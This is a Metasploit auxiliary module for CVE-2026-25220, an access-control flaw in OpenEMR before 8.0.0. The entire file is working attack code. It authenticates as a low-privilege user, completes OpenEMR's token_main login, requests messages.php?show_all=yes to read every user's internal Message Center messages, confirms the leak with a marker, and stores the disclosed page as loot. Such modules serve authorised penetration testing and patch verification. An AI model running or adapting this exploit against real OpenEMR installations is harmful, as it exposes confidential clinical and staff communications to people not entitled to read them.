##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message Center Cross-User Disclosure via show_all',
        'Description' => %q{
          Broken access control / information disclosure (CWE-639) in OpenEMR prior to
          8.0.0. interface/main/messages/messages.php passes the GET parameter show_all
          directly to getPnotesByUser(); show_all=yes matches assigned_to LIKE '_%' (all
          users) with no admin ACL check on the data fetch (the admin/super check only
          hides the "Show All" link in the UI). Any authenticated user can read every
          user's internal Message Center messages via messages.php?show_all=yes.

          This module authenticates as a low-privilege user, performs the OpenEMR
          two-phase (token_main) login, then issues a differential request to confirm the
          cross-user disclosure: a seeded admin-owned message marker is invisible under
          show_all=no but visible under show_all=yes.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author / researcher
          'AMENDER' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25220']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('MARKER', [true, 'Seeded cross-user message marker to confirm disclosure', 'AMNDRLEAKx7'])
      ]
    )
  end

  # Seed the PHP session by hitting the login screen, returns cookies
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    # Fall back to the classic login_screen.php endpoint if the above is not present
    unless res && res.code == 200
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
        'vars_get' => { 'site' => datastore['SITE'] }
      )
    end
    return nil unless res

    res.get_cookies
  end

  # Perform the authenticated two-phase (token_main) OpenEMR login.
  # Returns the finalized session cookie string, or nil on failure.
  def login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return nil
    end

    location = res.headers['Location'].to_s

    # Detect authentication failure by the login-screen bounce, never by code.
    if location =~ /login_screen\.php/ || location =~ /error=1/ ||
       res.body.to_s =~ /login_screen\.php/ || res.body.to_s =~ /error=1/
      print_error('Authentication failed (bounced to login screen)')
      return nil
    end

    # Refresh cookies: the session id rotates after login.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Two-phase login: the login POST 302s to main.php?token_main=...; the session
    # is NOT authenticated until that exact redirect URL is fetched.
    unless location =~ /token_main/
      print_error('Login did not return the expected token_main redirect')
      return nil
    end

    final = fetch_redirect(location, cookies)
    unless final
      print_error('Failed to finalize session (token_main redirect)')
      return nil
    end

    refreshed = final.get_cookies
    cookies = refreshed unless refreshed.nil? || refreshed.empty?

    cookies
  end

  # GET the token_main redirect target (absolute or relative) to finalize the session.
  def fetch_redirect(location, cookies)
    uri = location
    vars_get = {}

    # Split a relative path + query string into uri + vars_get.
    if location =~ %r{^https?://}
      begin
        parsed = URI.parse(location)
        uri = parsed.path
        parsed.query.to_s.split('&').each do |pair|
          k, v = pair.split('=', 2)
          vars_get[k] = v.to_s
        end
      rescue URI::InvalidURIError
        uri = location
      end
    elsif location.include?('?')
      path, query = location.split('?', 2)
      uri = path
      query.to_s.split('&').each do |pair|
        k, v = pair.split('=', 2)
        vars_get[k] = v.to_s
      end
    end

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(uri),
      'cookie' => cookies,
      'vars_get' => vars_get
    )
  end

  # Request the Message Center with a given show_all value (threading cookie + site).
  def request_messages(cookies, show_all)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'show_all' => show_all
      }
    )
  end

  def failure_body?(body)
    return true if body.nil?

    body =~ /Site ID is missing/i ||
      body =~ /login_screen\.php/ ||
      body =~ /session.{0,10}timeout/i ||
      body =~ /\bauthentication\b/i
  end

  def run
    marker = datastore['MARKER']

    cookies = seed_session
    if cookies.nil?
      print_error('Failed to seed PHP session (login screen unreachable)')
      return
    end

    cookies = login(cookies)
    return if cookies.nil?

    print_good("Authenticated as '#{datastore['USERNAME']}' (session finalized)")

    # Baseline: the marker must NOT be visible to a low-priv user under show_all=no.
    base = request_messages(cookies, 'no')
    unless base
      print_error('No response to baseline (show_all=no) request')
      return
    end

    if failure_body?(base.body)
      print_error('Session invalid on baseline request (timeout / Site ID missing)')
      return
    end

    baseline_has_marker = base.body.to_s.include?(marker)

    # Exploit: cross-user disclosure under show_all=yes.
    leak = request_messages(cookies, 'yes')
    unless leak
      print_error('No response to exploit (show_all=yes) request')
      return
    end

    if failure_body?(leak.body)
      print_error('Session invalid on exploit request (timeout / Site ID missing)')
      return
    end

    unless leak.body.to_s.include?(marker)
      print_error("Marker '#{marker}' not disclosed under show_all=yes (target may be patched or not seeded)")
      return
    end

    if baseline_has_marker
      print_warning("Marker '#{marker}' also visible under show_all=no; cannot prove differential disclosure, but marker leaked")
    else
      print_good('Differential confirmed: marker hidden under show_all=no, disclosed under show_all=yes')
    end

    print_good("Cross-user disclosure confirmed: admin-owned message marker '#{marker}' leaked to low-priv user")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message Center Cross-User Disclosure (CVE-2026-25220)',
      refs: references,
      info: "Marker '#{marker}' disclosed via messages.php?show_all=yes"
    )

    path = store_loot(
      'openemr.messages.disclosure',
      'text/html',
      rhost,
      leak.body.to_s,
      'messages_show_all.html',
      'OpenEMR cross-user Message Center disclosure'
    )
    print_good("Disclosed content stored in: #{path}")
  end
end
